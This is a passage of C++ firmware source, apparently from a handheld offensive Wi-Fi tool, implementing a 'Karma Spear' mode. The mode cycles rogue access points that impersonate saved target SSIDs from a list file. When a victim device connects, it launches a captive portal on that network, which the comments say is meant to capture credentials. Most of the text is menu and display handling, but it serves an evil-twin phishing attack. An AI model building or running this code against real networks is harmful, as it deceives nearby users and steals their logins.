    d.fillRect(tx, lay::px(d, 20), lay::px(d, 40), lay::px(d, 20), color::Black);
    char v[16]; snprintf(v, sizeof(v), "%d s", remain < 0 ? 0 : remain); d.text(tx, lay::px(d, 30), v);
    int cx = d.textWidth("Connected Client: ");
    d.fillRect(cx, lay::px(d, 40), lay::px(d, 40), lay::px(d, 20), color::Black);
    snprintf(v, sizeof(v), "%d", clients); d.text(cx, lay::px(d, 50), v);
    d.flush();
  }

  // ================= Karma Spear =================
  // V1 karmaSpear: AUTO mode on by default cycles every target; p/space holds the
  // current AP (freezes the countdown) and, from the list, resumes AUTO; a adds a
  // target (persisted to KarmaList.txt); a hit KEEPS the portal up to capture creds.
  void enterSpear(Context& ctx) {
    spearN_ = 0;
    spearFileMissing_ = !storage().exists("/evil/KarmaList.txt");   // V1: " No KarmaFile." vs " KarmaFile empty."
    storage().forEachLine("/evil/KarmaList.txt", [&](const String& s) {
      String t = s; t.trim();
      if (t.length() > 0 && t.length() <= 32 && spearN_ < kSpearMax) {
        strncpy(spear_[spearN_], t.c_str(), 32); spear_[spearN_][32] = '\0'; spearN_++;
      }
      return true;
    });
    if (spearN_ == 0) {   // V1 bounced to the menu; instead offer to seed the list (feedback: add a target when the list is empty)
      spearSel_ = 0; spearTop_ = 0;
      addIn_.reset(); state_ = SPEAR_ADD;
      addIn_.draw(ctx.display, spearFileMissing_ ? "No list. Add target+Enter:" : "List empty. Add target+Enter:");
      return;
    }
    spearSel_ = 0; spearTop_ = 0;
    autoMode_ = true;                 // V1: autoMode defaults on -> deploy at once
    startSpearDeploy(ctx);
  }

  // LIST view (AUTO paused): pick/resume/add/exit (V1 non-auto branch).
  Tick runSpearList(Context& ctx) {
    if (spearN_ == 0) {   // empty list: only add a target or leave - never deploy an empty SSID
      if (ctx.nav == Nav::BACK) { state_ = SELECT; dirty_ = true; return Tick::CONTINUE; }
      if (ctx.key == 'a' || ctx.key == 'p' || ctx.key == ' ' || ctx.nav == Nav::SELECT) {
        addIn_.reset(); state_ = SPEAR_ADD; addIn_.draw(ctx.display, "List empty. Add target+Enter:"); return Tick::CONTINUE;
      }
      if (dirty_) { drawSpearList(ctx); dirty_ = false; }
      return Tick::CONTINUE;
    }
    if (ctx.key == 'a') {             // V1 'a': add a target by typing it
      addIn_.reset(); state_ = SPEAR_ADD;
      addIn_.draw(ctx.display, "Add target SSID, then Enter:");
      return Tick::CONTINUE;
    }
    if (ctx.key == 'p' || ctx.key == ' ') {   // V1 p/space: resume AUTO
      autoMode_ = true; startSpearDeploy(ctx); return Tick::CONTINUE;
    }
    switch (ctx.nav) {
      case Nav::BACK: state_ = SELECT; dirty_ = true; return Tick::CONTINUE;
      case Nav::UP:   if (spearSel_ > 0) spearSel_--; dirty_ = true; break;
      case Nav::DOWN: if (spearSel_ < spearN_ - 1) spearSel_++; dirty_ = true; break;
      case Nav::SELECT:                 // ENTER: deploy this target (manual)
        autoMode_ = false; startSpearDeploy(ctx); return Tick::CONTINUE;
      case Nav::RIGHT:                  // Nav alias for 'p' (resume AUTO) on keyboard-less devices (StickS3/StickC/Fire)
        autoMode_ = true; startSpearDeploy(ctx); return Tick::CONTINUE;
      case Nav::LEFT:                   // Nav alias for 'a' (add target) on keyboard-less devices
        addIn_.reset(); state_ = SPEAR_ADD; addIn_.draw(ctx.display, "Add target SSID, then Enter:"); return Tick::CONTINUE;
      default: break;
    }
    if (dirty_) { drawSpearList(ctx); dirty_ = false; }
    return Tick::CONTINUE;
  }
  // V1 spDrawLine list: header ([AUTO]/[PAUSE]) + targets from KarmaList.txt.
  void drawSpearList(Context& ctx) {
    Display& d = ctx.display;
    d.clear(theme().menuBg);
    char b[48];
    snprintf(b, sizeof(b), d.width() < 240 ? "SPEAR %s t:%d" : "KARMA SPEAR  %s  targets:%d", autoMode_ ? "[AUTO]" : "[PAUSE]", spearN_);   // AWOK Mini: compact header that fits 128px
    d.setText(autoMode_ ? color::Green : color::Yellow, theme().menuBg, lay::body(d)); d.text(lay::px(d, 2), lay::px(d, 2), b);   // V1 spDrawLine: size 1.0, header green(auto)/yellow(pause)
    d.setText(color::DarkGray, theme().menuBg, lay::body(d)); d.text(lay::px(d, 2), lay::px(d, 15), "from /evil/KarmaList.txt");
    const int lh = d.fontHeight() + lay::px(d, 4);   // V1 12px row pitch at size 1.0
    const int rows = 8;
    if (spearTop_ > spearSel_) spearTop_ = spearSel_;
    if (spearSel_ >= spearTop_ + rows) spearTop_ = spearSel_ - rows + 1;
    for (int r = 0; r < rows; ++r) {
      int li = spearTop_ + r; if (li >= spearN_) break;
      bool cur = (li == spearSel_);
      snprintf(b, sizeof(b), "%c%.*s", cur ? '>' : ' ', lay::fit(34, d.width() / 6 - 1), spear_[li]);
      d.setText(cur ? theme().menuTextFocus : theme().menuTextUnfoc, theme().menuBg, lay::body(d));
      d.text(lay::px(d, 2), lay::px(d, 28) + r * lh, b);
    }
    d.setText(color::Cyan, theme().menuBg, lay::body(d));
    d.text(lay::px(d, 2), d.height() - lay::px(d, 10),
           d.width() < 240 ? ";. go a=add `=exit"            // AWOK Mini: terse legend that fits 128px
                           : ";/. pick ENTER go a add p auto ` exit");
    d.flush();
  }
  // V1 'a' add-target text entry; persists the new SSID to KarmaList.txt.
  Tick runSpearAdd(Context& ctx) {
    // BACK/SELECT leave the text field: drop text mode so the spear LIST and
    // DEPLOY screens get ';.,/' back as navigation (prev/next target, scroll).
    if (ctx.nav == Nav::BACK) { addIn_.endEdit(); state_ = (spearN_ == 0) ? SELECT : SPEAR_LIST; dirty_ = true; return Tick::CONTINUE; }   // cancel on an empty list -> menu (no dead empty list)
    if (ctx.nav == Nav::SELECT) {
      String ns = addIn_.value(); ns.trim();
      if (ns.length() > 0 && ns.length() <= 32 && spearN_ < kSpearMax) {
        strncpy(spear_[spearN_], ns.c_str(), 32); spear_[spearN_][32] = '\0';
        spearSel_ = spearN_; spearN_++;
        storage().appendLine("/evil/KarmaList.txt", ns);   // V1 persists to the file
      }
      addIn_.endEdit();
      state_ = SPEAR_LIST; dirty_ = true; return Tick::CONTINUE;
    }
    if (ctx.key) { addIn_.feed(ctx.key); addIn_.draw(ctx.display, "Add target SSID, then Enter:"); }
    return Tick::CONTINUE;
  }
  void startSpearDeploy(Context& ctx) {
    apSsid_ = spear_[spearSel_];
    karma_detail::startBareAP(apSsid_);   // V1 spDeploy: bare AP, no portal/DNS, no MAC rand
    apStart_ = millis(); paused_ = false; pausedAccum_ = 0; pauseStart_ = 0;
    state_ = SPEAR_DEPLOY; ctx.display.clear(color::Black);
  }
  // V1 spDeploy: p/space holds (freezes countdown), ,/. prev/next, DEL -> list,
  // a client connect = success (hold 2.5 s, then stand a portal), timeout -> next
  // (AUTO, wrap) or list (manual). All spear screens render at text size 1.0.
  Tick runSpearDeploy(Context& ctx) {
    // V1 spDeploy: bare AP (no DNS/WebServer to pump during the deploy window).
    uint32_t now = millis();
    if (ctx.key == 'p' || ctx.key == ' ' || ctx.nav == Nav::SELECT) {       // pause toggle (freeze countdown); SELECT = Nav alias for keyboard-less devices (StickS3/StickC/Fire)
      paused_ = !paused_;
      if (paused_) pauseStart_ = now; else pausedAccum_ += now - pauseStart_;
    }
    if (ctx.nav == Nav::BACK) {   // V1 DEL (ret=4): drop to the list, pause AUTO
      karma_detail::stopBareAP();
      autoMode_ = false; state_ = SPEAR_LIST; dirty_ = true; return Tick::CONTINUE; }
    // Prev/next. V1 AUTO (ret 2/3) wraps the whole list; V1 manual (ENTER-from-list)
    // does NOT wrap: at either end it breaks back to the LIST (ino L12036-12038).
    if (ctx.nav == Nav::DOWN || ctx.nav == Nav::RIGHT) {   // next target
      karma_detail::stopBareAP();
      if (autoMode_) { spearSel_ = (spearSel_ + 1) % spearN_; startSpearDeploy(ctx); }
      else if (spearSel_ < spearN_ - 1) { spearSel_++; startSpearDeploy(ctx); }
      else { state_ = SPEAR_LIST; dirty_ = true; }   // boundary -> list (no wrap)
      return Tick::CONTINUE; }
    if (ctx.nav == Nav::UP || ctx.nav == Nav::LEFT) {     // prev target
      karma_detail::stopBareAP();
      if (autoMode_) { spearSel_ = (spearSel_ - 1 + spearN_) % spearN_; startSpearDeploy(ctx); }
      else if (spearSel_ > 0) { spearSel_--; startSpearDeploy(ctx); }
      else { state_ = SPEAR_LIST; dirty_ = true; }   // boundary -> list (no wrap)
      return Tick::CONTINUE; }

    int clients = WiFi.softAPgetStationNum();
    Display& d = ctx.display;
    if (clients > 0) {   // V1: hit -> success screen (size 1.0), delay(2500), then
      d.clear(color::Black);                                   // createCaptivePortal on the win.
      d.setText(color::Green, color::Black, lay::body(d)); d.text(lay::px(d, 2), lay::px(d, 40), "KARMA SUCCESS");
      char b[48]; snprintf(b, sizeof(b), "on %.*s", lay::fit(28, d.width() / 6 - 3), apSsid_.c_str());
      d.setText(color::White, color::Black, lay::body(d)); d.text(lay::px(d, 2), lay::px(d, 58), b);
      d.setText(color::Cyan, color::Black, lay::body(d)); d.text(lay::px(d, 2), lay::px(d, 76), d.width() < 240 ? "portal up..." : "launching portal on it...");
      d.flush();
      successAt_ = millis(); successPortalUp_ = false;   // bare AP stays up (V1 delay 2500)
      state_ = SPEAR_SUCCESS; return Tick::CONTINUE;
    }

    uint32_t base = paused_ ? pauseStart_ : now;
    int remain = (int)(kAutoApMs / 1000) - (int)((base - apStart_ - pausedAccum_) / 1000);
    if (!paused_ && remain <= 0) {   // timeout: AUTO -> next (wrap), manual -> list
      karma_detail::stopBareAP();
      if (autoMode_) { spearSel_ = (spearSel_ + 1) % spearN_; startSpearDeploy(ctx); }
      else           { state_ = SPEAR_LIST; dirty_ = true; }
      return Tick::CONTINUE;
    }

    d.fillRect(0, 0, d.width(), lay::px(d, 70), color::Black);
    d.setText(color::Orange, color::Black, lay::body(d)); d.text(lay::px(d, 2), lay::px(d, 2), d.width() < 240 ? "SPEAR deploying" : "KARMA SPEAR - deploying");
    char b[48];
    snprintf(b, sizeof(b), "SSID: %.*s", lay::fit(30, d.width() / 6 - 6), apSsid_.c_str());
    d.setText(color::White, color::Black, lay::body(d)); d.text(lay::px(d, 2), lay::px(d, 18), b);
    if (paused_) { d.setText(color::Yellow, color::Black, lay::body(d)); d.text(lay::px(d, 2), lay::px(d, 36), "PAUSED - AP held up"); }
    else { snprintf(b, sizeof(b), "time left: %d s", remain < 0 ? 0 : remain);
           d.setText(color::Cyan, color::Black, lay::body(d)); d.text(lay::px(d, 2), lay::px(d, 36), b); }
    snprintf(b, sizeof(b), "clients: %d", clients);
    d.setText(color::White, color::Black, lay::body(d)); d.text(lay::px(d, 2), lay::px(d, 54), b);
    d.setText(color::DarkGray, color::Black, lay::body(d)); d.text(lay::px(d, 2), d.height() - lay::px(d, 10), d.width() < 240 ? "p hold ;/. ` list" : "p hold ;/. prev/next ` list");
    d.flush();
    return Tick::CONTINUE;
  }
  // V1 success tail: hold the success screen with the bare AP still up for ~2.5 s
  // (V1 delay(2500)), then tear it down and stand a portal on the winning SSID
  // (V1 createCaptivePortal; the V2 analog serves the configured single-file page -
  // the full multi-route captive portal lives in a separate module -> shared_needs).
  Tick runSpearSuccess(Context& ctx) {
    if (!successPortalUp_) {
      if (millis() - successAt_ >= 2500) {       // V1 delay(2500)
        karma_detail::stopBareAP();              // V1 spDeploy softAPdisconnect
        karma_detail::startPortal(apSsid_);      // V1 createCaptivePortal on the win
        successPortalUp_ = true;
      }
      return Tick::CONTINUE;                      // hold success screen, bare AP up
    }
    karma_detail::pump();
    if (ctx.nav == Nav::BACK) {
      karma_detail::stopPortal(); WiFi.mode(WIFI_STA);
      state_ = SELECT; dirty_ = true;
    }
    return Tick::CONTINUE;
  }

  void waitMsg(Context& ctx, const char* msg) {
    Display& d = ctx.display;
    d.clear(color::Black);
    d.setText(color::White, color::Black, lay::title(d));
    d.text((d.width() - (int)strlen(msg) * lay::px(d, 10)) / 2, d.height() / 2, msg);
    d.flush();
  }

  // ---- state ----
  State    state_ = SELECT;
  int      menuSel_ = 0;
  bool     dirty_ = true;
  Marquee  mq_;                 // focused captured-SSID scroll (shared AP-list marquee)
  int      focW_ = 0; float focSz_ = 1.0f;
  int      lastCount_ = -1;
  int      capCount_ = 0, pickSel_ = 0, pickTop_ = 0;
  // AP attack
  String   apSsid_;
  uint32_t apStart_ = 0, resultUntil_ = 0;
  int      apClients_ = 0;
  bool     apInit_ = false;
  // Karma Attack "Save <ssid> ?" popup (V1 startAPWithSSIDKarma tail)
  uint32_t askAt_ = 0;
  bool     askDrawn_ = false;
  // auto
  uint32_t lastHop_ = 0, lastDot_ = 0;
  int      hopIdx_ = 0, dotState_ = 0;
  bool     waitDrawn_ = false;
  // spear
  static constexpr int kSpearMax = 48;
  char     spear_[kSpearMax][33];
  int      spearN_ = 0, spearSel_ = 0, spearTop_ = 0;
  bool     spearFileMissing_ = false;
  bool     autoMode_ = true;                 // V1 autoMode (cycle targets)
  bool     paused_ = false;                  // V1 spDeploy pause (freeze countdown)
  uint32_t pausedAccum_ = 0, pauseStart_ = 0;
  uint32_t successAt_ = 0;                    // V1 spDeploy success delay(2500) hold
  bool     successPortalUp_ = false;         // portal stood up after the hold
  portal_detail::TextInput addIn_;           // V1 'a' add-target entry
};

}  // namespace evil
